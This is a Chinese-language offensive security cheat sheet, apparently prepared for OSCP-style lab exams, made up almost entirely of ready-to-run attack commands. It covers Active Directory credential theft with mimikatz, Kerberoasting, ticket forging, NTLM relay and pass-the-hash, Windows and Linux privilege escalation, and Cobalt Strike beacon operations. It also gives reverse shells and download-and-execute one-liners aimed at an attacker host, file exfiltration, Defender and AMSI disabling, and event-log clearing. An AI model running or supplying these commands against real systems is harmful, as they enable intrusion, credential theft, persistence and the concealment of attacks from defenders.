# 快速参考速查表

> 整合所有进攻辅助表 + mimikatz + CS beacon + PowerShell/PowerView

---

## AD 速查表

### 初始化

```bash
# HTTP 服务器
python server.py --bind 0.0.0.0 80

# 批量生成 reverse shell
for port in 80 443 445 {8085..8087}; do
  msfvenom -p windows/x64/shell_reverse_tcp LHOST={source_ip} LPORT=$port -f exe -o $port.exe
done

# 批量下载
foreach ($port in 80,443,445+8085..8087) {
  iwr -Uri "http://{source_ip}/temp/$port.exe" -OutFile "$port.exe"
}

# 常用工具下载
iwr -uri http://{source_ip}/Windows/mimikatz.exe -Outfile mimikatz.exe
iwr -uri http://{source_ip}/Windows/PowerView.ps1 -Outfile PowerView.ps1
iwr -uri http://{source_ip}/Windows/winPEASany_ofs.exe -Outfile winPEASany_ofs.exe
iwr -uri http://{source_ip}/Windows/SharpHound.exe -Outfile SharpHound.exe
iwr -uri http://{source_ip}/Windows/Rubeus.exe -Outfile Rubeus.exe
iwr -uri http://{source_ip}/Windows/chisel.exe -Outfile chisel.exe
iwr -uri http://{source_ip}/Windows/adPEAS.ps1 -Outfile adPEAS.ps1
iwr -uri http://{source_ip}/Windows/ligolo-agent.exe -Outfile ligolo-agent.exe

# BloodHound
sudo neo4j start && bloodhound

# MSF Listener
msfconsole -x "use exploit/multi/handler; set PAYLOAD windows/x64/shell_reverse_tcp; set LHOST {source_ip}; set LPORT 8085; exploit"
```

### 域内枚举

```bash
# 网络扫描
rustscan -t 4000 --tries 3 --ulimit 5000 -a {target_ip} -- -A -T4 -oA nmap_{target_ip}_out
enum4linux-ng -t 10 -A -C -u {user} -p/-H {pass/hash} {target_ip} -oA enum_{target_ip}_out
ldapsearch -v -x -b "DC=oscp,DC=exam" -H ldap://{target_ip}

# 主机枚举
.\winPEASany_ofs.exe log=result.out

# Mimikatz 凭据提取
.\mimikatz.exe
privilege::debug
sekurlsa::logonpasswords          # 转储所有已登录用户凭据
sekurlsa::tickets                 # 内存中的 Kerberos 票据

# Impacket secretsdump（备用）
impacket-secretsdump {user}:'{pass}'@{target_ip}
```

### 域攻击

```bash
# Kerberoasting
.\Rubeus.exe kerberoast /outfile:hashes.kerberoast
sudo impacket-GetUserSPNs -request -dc-ip {DC_IP} {domain}/{user} -outputfile hashes.kerberoast
sudo hashcat -m 13100 hashes.kerberoast {passwd_dict} -r /usr/share/hashcat/rules/best64.rule --force

# ASREPRoasting
.\Rubeus.exe asreproast /nowrap
sudo impacket-GetNPUsers -request -dc-ip {DC_IP} {domain}/{user} -outputfile hashes.asreproast
sudo hashcat -m 18200 hashes.asreproast {passwd_dict} -r /usr/share/hashcat/rules/best64.rule --force

# 银票攻击
whoami /user    # 获取 SID（最后面的一组数字不要）
impacket-ticketer -nthash {ntlm_hash} -domain-sid {sid} -domain {domain} -dc-ip {DC_IP} -spn mssql/ms02.oscp.exam Administrator
export KRB5CCNAME=$PWD/Administrator.ccache
impacket-mssqlclient -k ms02.oscp.exam

# NTLM Hash 提取
reg save HKLM\SAM C:\programdata\SAM
reg save HKLM\SYSTEM C:\programdata\SYSTEM
download SAM && download SYSTEM
impacket-secretsdump -sam SAM -system SYSTEM LOCAL

# 本地密码重用检查
crackmapexec smb {target_ip} --local-auth -u {user} -H {hash}
netexec smb {target_ip} --local-auth -u {user} --hash {hash}

# BloodHound
.\Sharphound.exe
# 关键查询：
# MATCH (m:Computer) RETURN m
# MATCH (m:User) RETURN m
# MATCH p = (c:Computer)-[:HasSession]->(m:User) RETURN p
```

### Net-NTLMv2 获取与中继

```bash
# 获取 Net-NTLMv2
sudo responder -I tun0
dir \\192.168.119.2\test          # 触发认证
hashcat -m 5600 paul.hash /usr/share/wordlists/rockyou.txt --force

# 中继
impacket-ntlmrelayx --no-http-server -smb2support -t {target_ip}        # 获取 SAM
impacket-ntlmrelayx --no-http-server -smb2support -t {target_ip} -c "powershell -enc ..."
```

### 密码及 Hash 利用

```bash
# 密码喷洒
netexec smb {target_ip} -u {user_dict} -p '<password>' -d {domain} --continue-on-success
crackmapexec smb {target_ip} -u {user_dict} -p "<password>" --shares

# 爆破 NTLM
hashcat -m 1000 hashes.dcsync {passwd_dict} -r /usr/share/hashcat/rules/best64.rule --force

# 查看 SMB 共享
smbclient //{target_ip}/wwwroot -U "domain/user"
```

### GPO 权限利用

```bash
# SharpGPOAbuse - 添加本地管理员
.\SharpGPOAbuse.exe --AddLocalAdmin --UserAccount charlotte --GPOName "Default Domain Policy"

# SharpGPOAbuse - 添加计划任务
.\SharpGPOAbuse.exe --AddComputerTask --TaskName "Update" --Author DOMAIN\Admin \
  --Command "cmd.exe" --Arguments "/c powershell.exe -nop -w hidden -c \"IEX (...)\"" \
  --GPOName "Vulnerable GPO" --FilterEnabled --TargetDnsName target.domain.com
```

### 域内横向

```bash
# netexec（批量命令执行）
netexec {proto} 10.10.12.13-14 -u {user_dict} -p {passwd_dict} -x "whoami /priv"
netexec smb 10.10.12.13-14 -u {user} -p {pass} --shares
netexec winrm 10.10.12.13-14 -u {user} -p {pass} --local-auth
# 支持: winrm/wmi/smb/rdp/vnc/ssh/ftp/ldap

# crackmapexec
crackmapexec {proto} 10.10.12.13-14 -u {user_dict} -p {passwd_dict} -x 'whoami /priv'
crackmapexec smb 10.10.12.13-14 -u {user} -p {pass} --shares
crackmapexec {proto} 10.10.12.13-14 -u {user} -p {pass} --sam/--lsa
# 支持: smb/winrm/ftp/ssh/mssql/rdp/ldap

# 有用户名密码
evil-winrm -i {target_ip} -u {user} -p {pass}
impacket-wmiexec {user}:{pass}@{target_ip}
impacket-psexec {user}:{pass}@{target_ip}
xfreerdp /u:{user} /d:{domain} /v:{target_ip} /p:{pass} /timeout:10000 /drive:/tmp /cert-ignore
smbclient //{target_ip}/{share} -U {user}

# 有 Hash
evil-winrm -i {target_ip} -u {user} -H {hash}
impacket-wmiexec -hashes :{hash} {user}@{target_ip}
impacket-psexec -hashes :{hash} {user}@{target_ip}
xfreerdp /u:{user} /d:{domain} /v:{target_ip} /pth:{hash} /timeout:10000 /drive:/tmp /cert-ignore
smbclient //{target_ip}/{share} -U {user} --pw-nt-hash {hash}

# 有 PFX
openssl pkcs12 -in auth.pfx -nokeys -out cert.pem
openssl pkcs12 -in auth.pfx -nocerts -out key.pem -nodes
evil-winrm -i {target_ip} -c cert.pem -k key.pem -S

# MSSQL 横向
impacket-mssqlclient Administrator:Lab123@{target_ip} -windows-auth
EXECUTE sp_configure 'show advanced options', 1; RECONFIGURE;
EXECUTE sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXECUTE xp_cmdshell 'whoami';
SELECT @@version;
SELECT name FROM sys.databases;
SELECT * FROM offsec.information_schema.tables;
select * from offsec.dbo.users;
```

### 端口转发 / 隧道

```bash
# netsh
netsh interface portproxy add v4tov4 listenport=2222 listenaddress={target_ip} connectport=22 connectaddress={source_ip}

# SSH
ssh -N -R 127.0.0.1:2080:10.4.50.215:5432 clay64@{source_ip} -i id_rsa
ssh -N -R 2080 clay64@{source_ip} -i id_rsa

# Chisel
# VPS: ./chisel server --port 9000 --reverse
# 目标: chisel.exe client {source_ip}:9000 R:socks

# Ligolo
# VPS: sudo ligolo-proxy -selfcert
# 目标: ligolo-agent.exe -connect {source_ip}:11601 -ignore-cert
# Ligolo: session → listener_add → interface_create → tunnel_start → interface_add_route
```

### 域内手动枚举（PowerView）

```powershell
Import-Module .\PowerView.ps1

# 用户
Get-NetUser | select cn
Get-NetUser -SPN | select samaccountname,serviceprincipalname

# 组
Get-NetGroup | select cn
Get-NetGroup "Sales Department" | select member

# 计算机
Get-NetComputer | select operatingsystem,dnshostname

# 本地管理员扫描
Find-LocalAdminAccess

# 域共享
Find-DomainShare

# 用户 ACE
Get-ObjectAcl -Identity stephanie
```

---

## Linux 速查表

### 终端加固

```bash
python -c 'import pty;pty.spawn("/bin/bash")';export TERM=xterm
Ctrl+Z; stty raw -echo; fg

# 或
script -qc /bin/bash /dev/null
Ctrl+Z
export TERM=xterm-256color && stty rows 30 columns 134 && reset && fg
```

### 初始化

```bash
python server.py --bind 0.0.0.0 80

# 批量生成 Linux payload
for port in 21 22 80 443 {8085..8087}; do
  msfvenom -p linux/x64/shell_reverse_tcp LHOST={source_ip} LPORT=$port -f elf -o $port.elf
done

# 批量下载
for port in 21 22 80 443 {8085..8087}; do
  wget http://{source_ip}/temp/$port.elf && chmod +x $port.elf
done

# 常用工具
wget http://{source_ip}/Linux/linpeas.sh && chmod 777 linpeas.sh && ./linpeas.sh > result.out
wget http://{source_ip}/Linux/pspy/pspy64 && chmod +x ./pspy64 && timeout 5m ./pspy64
```

### 提权命令备忘

```bash
# 基础枚举
id
uname -a
netstat -antlp || ss -lnt                # 本地监听端口
ls -la ~ && ls -la /opt && ls -la / && ls -la /tmp
cat /etc/passwd && ls -l /etc/passwd
find / -name *backup* 2>/dev/null
find / -writable -type d 2>/dev/null
env && history
sudo -l

# glibc 漏洞（<2.35 CVE-2023-4911）
ldd --version
curl -X POST -F "file=@/lib/x86_64-linux-gnu/libc.so.6" http://{source_ip}/

# 计划任务
grep "CRON" /var/log/syslog || cat /var/log/cron.log
ls -lah /etc/cron* && cat /etc/crontab

# SUID
find / -perm -u=s -type f 2>/dev/null
/usr/sbin/getcap -r / 2>/dev/null
# 参考: https://gtfobins.github.io

# 内核漏洞
cat /etc/issue && uname -r && arch
searchsploit "linux kernel Ubuntu 16 Local Privilege Escalation"
```

### 隧道转发

```bash
socat -ddd TCP-LISTEN:2345,fork TCP:{target_ip}:5432
ssh -N -L 0.0.0.0:4455:{target_ip}:445 clay64@{target_ip}
ssh -N -D 0.0.0.0:2080 clay64@{target_ip}         # SOCKS 动态
ssh -N -R 127.0.0.1:2080:10.4.50.215:5432 clay64@{source_ip} -i id_rsa
```

### 生成密码及爆破

```bash
crunch 6 6 -t Lab%%% > wordlist
hydra -l eve -P wordlist 192.168.50.214 -t 4 ssh -V
```

### 文件上传 / 持久化

```bash
# 上传
zip archive.zip document.txt
tar -czvf archive.tar.gz my_folder/
curl -X POST -F "file=@result.out" http://{source_ip}/

# 持久化（SSH 密钥）
echo "ssh-ed25519 AAAA... clay64@KALI" >> /root/.ssh/authorized_keys

# 计划任务
echo "* * * * * /tmp/rev.elf" | crontab -
```

---

## Windows 速查表

### 初始化

```bash
# 下载 Windows 提权工具
iwr -uri http://{source_ip}/Windows/cve/CVE-2023-29360.exe -Outfile CVE-2023-29360.exe
iwr -uri http://{source_ip}/Windows/PowerUp.ps1 -Outfile PowerUp.ps1
iwr -uri http://{source_ip}/Windows/winPEASany_ofs.exe -Outfile winPEASany_ofs.exe
iwr -uri http://{source_ip}/Windows/SigmaPotato.exe -Outfile SigmaPotato.exe
iwr -uri http://{source_ip}/Windows/SharpEfsPotato.exe -Outfile SharpEfsPotato.exe
iwr -uri http://{source_ip}/Windows/nc64.exe -Outfile nc.exe

# DLL 和 Service EXE 格式
msfvenom -p windows/x64/shell_reverse_tcp LHOST={source_ip} LPORT=8085 -f dll -o rev.dll
msfvenom -p windows/x64/shell_reverse_tcp LHOST={source_ip} LPORT=8085 -f exe-service -o s_rev.exe
```

### 提权命令备忘

```bash
# 自动枚举
.\winPEASany_ofs.exe log=result.out

# 用户权限
whoami /priv

# SeImpersonatePrivilege → Potato 系列
.\SigmaPotato "net user john password123! /add"
.\SigmaPotato "net localgroup administrators john /add"
.\SigmaPotato.exe --revshell {source_ip} 443
.\SharpEfsPotato.exe -p 8085.exe

# SeDebugPrivilege
powershell -ep bypass
ipmo .\psgetsys.ps1
ImpersonateFromParentPid -ppid 556 -command "c:\programdata\8085.exe"

# PowerShell 历史
Get-History
(Get-PSReadlineOption).HistorySavePath
type (Get-PSReadlineOption).HistorySavePath

# MSI 提权
reg query HKLM\SOFTWARE\Policies\Microsoft\windows\Installer /v AlwaysInstal1Elevated
msfvenom -p windows/x64/shell_reverse_tcp LHOST={source_ip} LPORT=8085 -f msi -o getAdmin.msi
msiexec /quiet /i C:\programdata\getAdmin.msi
```

### 服务二进制劫持

```bash
# 查找运行中服务
Get-CimInstance -ClassName win32_service | Select Name,State,PathName | Where-Object {$_.State -like 'Running'}

# 检查权限
icacls "C:\PROGRA~2\SYSTEM~1\WService.exe"

# 查看服务详细信息
sc qc WindowsScheduler

# 替换二进制
move "C:\PROGRA~2\SYSTEM~1\WService.exe" ./bak.exe
move ./xxx.exe "C:\PROGRA~2\SYSTEM~1\WService.exe"
```

### 未引用服务路径 / PowerUp

```bash
# 查找未加引号的服务路径
wmic service get name,pathname | findstr /i /v "C:\Windows\\" | findstr /i /v "\"\"\"

# PowerUp 审计
powershell -ep bypass
. .\PowerUp.ps1
Get-ModifiableServiceFile
Get-UnquotedService
Invoke-AllChecks

# PowerUp 自动利用
Install-ServiceBinary -Name 'mysql'
Write-ServiceBinary -Name 'GammaService' -Path "C:\Program Files\Enterprise Apps\Current.exe"
```

### 定时任务

```bash
schtasks /query /fo LIST /v | findstr "Author:" | findstr /v "Microsoft Corporation"
schtasks /query /fo LIST /v
schtasks /run /tn "任务名"
```

### 内核漏洞

```bash
systeminfo
python wes.py systeminfo
.\CVE-2023-29360.exe
```

### DLL 劫持

```bash
# 查找非系统程序
Get-ItemProperty "HKLM:\SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*" | select displayname

# 编译恶意 DLL
x86_64-w64-mingw32-gcc TextShaping.cpp --shared -o TextShaping.dll

# 常见劫持目标
# C:\FileZilla\FileZilla FTP Client\
```

### 定位文件权限 / 搜索可疑文件

```bash
icacls "C:\Program Files"

# 快速搜索
dir /a /b c:\
dir /s /a /b "C:\Users" | findstr /v /i "\\AppData\\"
reg query "HKEY_CURRENT_USER\software\SimonTatham\PuTTY\Sessions"
Get-ChildItem -Path C:\ -Include *.kdbx -File -Recurse -ErrorAction SilentlyContinue
Get-ChildItem -Path C:\ -Include *backup* -File -Recurse -ErrorAction SilentlyContinue
Get-ChildItem -Path C:\ -Filter .git -Recurse -Force -Directory -ErrorAction SilentlyContinue
```

### 服务操作 / 用户管理

```bash
# 停止/启动服务
net stop mysql
net start mysql
Stop-Service mysql
Start-Service mysql
shutdown /r /t 0     # 重启

# 切换用户
runas /user:backupadmin cmd

# 添加用户
net user john password123! /add
net localgroup administrators john /add

# 远程桌面
reg add "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Terminal Server" /v "fDenyTSConnections" /t REG_DWORD /d 0 /f
xfreerdp /u:john /p:password123! /v:{target_ip} /cert:ignore /drive:/tmp

# 添加进远程桌面组
net localgroup "Remote Desktop Users" {user} /add
```

### 杀软 / 防火墙

```bash
# 关闭 Defender
Set-MpPreference -DisableRealtimeMonitoring $true
reg add "HKEY_LOCAL_MACHINE\SOFTWARE\Policies\Microsoft\Windows Defender" /v "DisableAntiSpyware" /d 1 /t REG_DWORD

# 防火墙规则
netsh advfirewall firewall add rule name="Allow RDP" protocol=TCP dir=in localport=3389 action=allow
netsh advfirewall set allprofiles state off
```

### 文件上传

```bash
tar -a -c -f "SYSTEM.zip" "SYSTEM"
(New-Object System.Net.WebClient).UploadFile('http://{source_ip}/', '.\result.out')
```

---

## Web 速查表

### 主动信息收集

```bash
sudo autorecon -vv {target_ip}

# 端口扫描
rustscan -t 4000 --tries 3 --ulimit 5000 -a {target_ip} -- -A -T4 -oA nmap_{target_ip}_out
nmap -A -T4 -p- {target_ip} -oA {target_ip}_out
nmap -sT --min-rate 3000 -p- {target_ip}
nmap -sU --top-ports 20 {target_ip}
nmap -sT -sC -sV -O -p85 {target_ip}
nmap --script=vuln -p80 {target_ip}

# SMB/SNMP 枚举
enum4linux-ng -t 10 -A -C -u {user} -p/-H {pass/hash} {target_ip} -oA enum_{target_ip}_out
smbmap -d {domain} -u {user} -p {pass} -H {target_ip}
snmpbulkwalk -c public -v2c {target_ip} .
snmpwalk -v2c -c {pass} {target_ip} NET-SNMP-EXTEND-MIB::nsExtendObjects
```

### 应用爆破

```bash
hydra -L {user_dict} -P {passwd_dict} ssh://{target_ip}
hydra -L {user_dict} -P {passwd_dict} rdp://{target_ip}
hydra -L {user_dict} -P {passwd_dict} ftp://{target_ip} -t 4
hydra -L {user_dict} -P {passwd_dict} mysql://{target_ip} -t 4
hydra -L {user_dict} -P {passwd_dict} {target_ip} http-post-form "/index.php:username=^USER^&password=^PASS^:F=incorrect"
```

### 反连命令

```bash
# Bash
/bin/bash -c "/bin/bash -i >& /dev/tcp/{source_ip}/8085 0>&1"

# PowerShell
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('{source_ip}',8085);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"

# msfvenom
msfvenom -p linux/x64/shell_reverse_tcp LHOST={source_ip} LPORT=8085 -f elf -o 8085.elf
msfvenom -p windows/x64/shell_reverse_tcp LHOST={source_ip} LPORT=8085 -f exe -o 8085.exe

# 下载并执行
cd /tmp && wget http://{source_ip}/temp/8085.elf && chmod +x 8085.elf && ./8085.elf

# ICP PowerShell 反连
powershell.exe -c "IEX(IWR http://{source_ip}/Windows/ICP.ps1 -UseBasicParsing); ICP {source_ip} 8085"

# NC
iwr -uri http://{source_ip}/Windows/nc64.exe -Outfile c:\programdata\nc.exe
.\nc.exe {source_ip} 8085 -e cmd

# NC listener
stty raw -echo; (stty size; cat) | nc -lvnp 8085
```

### 代理转发

```bash
# GOST
nohup gost -L=:60531 &

# 基础代理设置
export http_proxy=http://proxy:port
export https_proxy=https://proxy:port
```

---

## Mimikatz 常用命令

```bash
# 基础
privilege::debug                    # 启用调试权限
token::elevate                      # 提升令牌

# 凭据提取
sekurlsa::logonpasswords            # 转储所有已登录用户的明文密码和哈希
sekurlsa::ekeys                     # 转储 Kerberos 加密密钥
sekurlsa::tickets                   # 列出所有 Kerberos 票据
sekurlsa::dpapi                     # 转储 DPAPI 缓存密钥

# 票据操作
kerberos::list                      # 列出 Kerberos 票据
kerberos::ptt <ticket.kirbi>        # 注入票据（Pass the Ticket）
kerberos::golden /user:Admin /domain:dev.cyberbotic.io /sid:S-1-5-21-... /krbtgt:<hash> /ptt
kerberos::purge                     # 清除所有票据

# Pass the Hash
sekurlsa::pth /user:Administrator /domain:dev.cyberbotic.io /ntlm:<hash> /run:cmd.exe

# DPAPI
dpapi::cred /in:<file>              # 获取凭据文件的主密钥 GUID
dpapi::cred /in:<file> /masterkey:<key>  # 用主密钥解密凭据

# LSASS
sekurlsa::minidump lsass.dmp        # 从 dump 文件读取
lsadump::lsa /patch                 # 从 LSA 转储
lsadump::sam                        # 从 SAM 转储
lsadump::secrets                    # 从 SECRETS 转储
lsadump::dcsync /domain:dev.cyberbotic.io /user:krbtgt  # DCSync

# 杂项
misc::cmd                           # 以 SYSTEM 运行 cmd
misc::skeleton                      # Skeleton Key 攻击
```

---

## Cobalt Strike Beacon 常用命令

### 基础操作

| 命令 | 功能 |
|------|------|
| `sleep 5` | 设置心跳 5 秒 |
| `sleep 0` | 交互模式（慎用） |
| `pwd` | 当前工作目录 |
| `cd <path>` | 切换目录 |
| `ls [path]` | 列出文件 |
| `getuid` | 当前用户身份 |
| `getsystem` | 尝试提权至 SYSTEM |
| `help [cmd]` | 获取帮助 |

### 进程与令牌

| 命令 | 功能 |
|------|------|
| `ps` | 列出进程 |
| `kill <PID>` | 终止进程 |
| `steal_token <PID>` | 窃取令牌 |
| `rev2self` | 放弃模拟 |
| `make_token <DOMAIN\user> <pass>` | 明文创建令牌 |
| `pth <DOMAIN\user> <NTLM>` | Pass the Hash |
| `spawnas <DOMAIN\user> <pass> <cmd>` | 以其他用户身份启动进程 |
| `spawnto <x86\|x64> <path>` | 修改 Fork & Run 生成进程 |

### Shell 执行

| 命令 | 功能 |
|------|------|
| `shell <cmd>` | 执行 cmd |
| `powershell <cmd>` | 执行 PowerShell |
| `execute <program> [args]` | 执行程序（有输出） |
| `run <program> [args]` | 执行程序（无输出） |
| `powerpick <cmd>` | 不生成 powershell.exe 执行 PS |
| `execute-assembly <exe> [args]` | 内存执行 .NET 程序集 |
| `inline-execute <bof.o> [args]` | 内联执行 BOF |

### 网络

| 命令 | 功能 |
|------|------|
| `net view [target]` | 列举网络主机 |
| `portscan <target> [ports] [type]` | 端口扫描 |
| `socks <port>` | 启动 SOCKS4 代理 |
| `socks <port> socks5` | 启动 SOCKS5 代理 |
| `rportfwd <lport> <host> <port>` | 反向端口转发 |
| `rportfwd stop <lport>` | 停止反向端口转发 |

### 横向移动

| 命令 | 功能 |
|------|------|
| `jump psexec <target> <listener>` | PsExec 横向 |
| `jump winrm <target> <listener>` | WinRM 横向 |
| `jump winrm64 <target> <listener>` | WinRM x64 横向 |
| `remote-exec wmi <target> <cmd>` | WMI 远程执行 |
| `remote-exec psexec <target> <cmd>` | PsExec 远程执行 |
| `browserpivot <pid> <x86\|x64>` | 浏览器枢纽 |

### 凭据与持久化

| 命令 | 功能 |
|------|------|
| `hashdump` | 转储密码哈希 |
| `logonpasswords` | Mimikatz 转储登录凭据 |
| `dcsync <domain> <user>` | DCSync 攻击 |
| `mimikatz <cmd>` | 执行 Mimikatz 命令 |
| `screenshot` | 截图 |
| `keylogger` | 键盘记录 |
| `ssh-key` | SSH 密钥管理 |

### 文件操作

| 命令 | 功能 |
|------|------|
| `download <file>` | 下载文件 |
| `upload <local> <remote>` | 上传文件 |
| `cp <src> <dst>` | 复制文件 |
| `mv <src> <dst>` | 移动文件 |
| `rm <file>` | 删除文件 |
| `mkdir <dir>` | 创建目录 |

### 会话管理

| 命令 | 功能 |
|------|------|
| `beacons` | 列出所有 Beacon |
| `note <text>` | 添加备注 |
| `exit` | 终止 Beacon |
| `link <host> <pipe>` | 连接 SMB Beacon |
| `unlink <host> [pid]` | 断开 SMB Beacon |
| `mode dns-txt` | 切换到 DNS TXT 模式 |

---

## 常用 PowerShell / PowerView 命令

### 基础枚举

```powershell
# 系统信息
Get-ComputerInfo
Get-WmiObject Win32_OperatingSystem
[System.Environment]::OSVersion.Version

# 网络
Get-NetIPAddress
Get-NetTCPConnection
Test-NetConnection -ComputerName <host> -Port <port>

# 用户和组
whoami /all
net user
net localgroup administrators
Get-LocalUser
Get-LocalGroupMember -Group "Administrators"

# 进程
Get-Process
Get-Process -IncludeUserName | Where-Object {$_.UserName -like "*Administrator*"}

# 服务
Get-Service | Where-Object {$_.Status -eq "Running"}
Get-WmiObject Win32_Service | Where-Object {$_.StartName -notlike "NT AUTHORITY*"} | Select Name, StartName

# 防火墙
Get-NetFirewallRule | Where-Object {$_.Enabled -eq "True" -and $_.Direction -eq "Inbound"} | select DisplayName

# 计划任务
Get-ScheduledTask | Where-Object {$_.State -ne "Disabled"}

# 已安装补丁
Get-HotFix
wmic qfe get Caption,Description,HotFixID,InstalledOn
```

### PowerView 完整命令列表

```powershell
# 域信息
Get-Domain
Get-DomainController
Get-ForestDomain
Get-DomainPolicyData
Get-DomainTrust

# 用户
Get-DomainUser -Identity <user> -Properties DisplayName, MemberOf
Get-DomainUser -LDAPFilter "(servicePrincipalName=*)" | select serviceprincipalname, samaccountname
Get-DomainUser -PreauthNotRequired

# 组
Get-DomainGroup | where Name -like "*Admins*"
Get-DomainGroupMember -Identity "Domain Admins"

# 计算机
Get-DomainComputer -Properties DnsHostName
Get-DomainComputer -Unconstrained
Get-DomainComputer | Get-DomainObjectAcl -ResolveGUIDs | ? { ... }

# OU
Get-DomainOU -Properties Name

# GPO
Get-DomainGPO -Properties DisplayName
Get-DomainGPOLocalGroup
Get-DomainGPOUserLocalGroupMapping -LocalGroup Administrators
Get-DomainGPOComputerLocalGroupMapping -ComputerIdentity <computer>

# ACL / 权限
Get-ObjectAcl -Identity <object> -ResolveGUIDs
Get-DomainObjectAcl -Identity <object> -ResolveGUIDs

# 共享
Find-DomainShare
Find-InterestingDomainShareFile

# 会话
Get-NetSession -ComputerName <computer>
Get-DomainGPOUserLocalGroupMapping

# 访问
Find-LocalAdminAccess
Test-AdminAccess -ComputerName <computer>

# 用户分析
Get-NetUser | select cn,lastlogon,lastlogontimestamp,pwdlastset
Find-UserField -SearchField Description -SearchTerm "pass"
```

### 文件传输 / 下载

```powershell
# WebClient (PowerShell 3.0+)
Invoke-WebRequest -Uri "http://attacker/file" -OutFile "output.exe"
iwr -Uri "http://attacker/file" -OutFile "output.exe"

# System.Net.WebClient
(New-Object System.Net.WebClient).DownloadFile("http://attacker/file", "output.exe")

# 无文件执行
IEX(New-Object Net.WebClient).DownloadString('http://attacker/script.ps1')
IEX(IWR http://attacker/script.ps1 -UseBasicParsing)

# BitsTransfer
Import-Module BitsTransfer
Start-BitsTransfer -Source http://attacker/file -Destination output.exe

# Certutil
certutil -urlcache -split -f http://attacker/file output.exe

# Base64 编码执行
powershell -enc <base64_encoded_command>
```

### AMSI 绕过 / 执行策略

```powershell
# 执行策略绕过
Set-ExecutionPolicy Bypass -Scope Process
powershell -ExecutionPolicy Bypass -File script.ps1
powershell -ep bypass

# AMSI 绕过（Base64）
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)

# 编码命令执行
$command = '...'
$bytes = [System.Text.Encoding]::Unicode.GetBytes($command)
$encodedCommand = [Convert]::ToBase64String($bytes)
powershell -EncodedCommand $encodedCommand
```

### 清除痕迹

```powershell
# 清除 PS 历史
Clear-History
Remove-Item (Get-PSReadlineOption).HistorySavePath

# 清除事件日志
Clear-EventLog -LogName Security
Clear-EventLog -LogName System
Clear-EventLog -LogName Application
wevtutil cl Security
wevtutil cl System
wevtutil cl Application
```
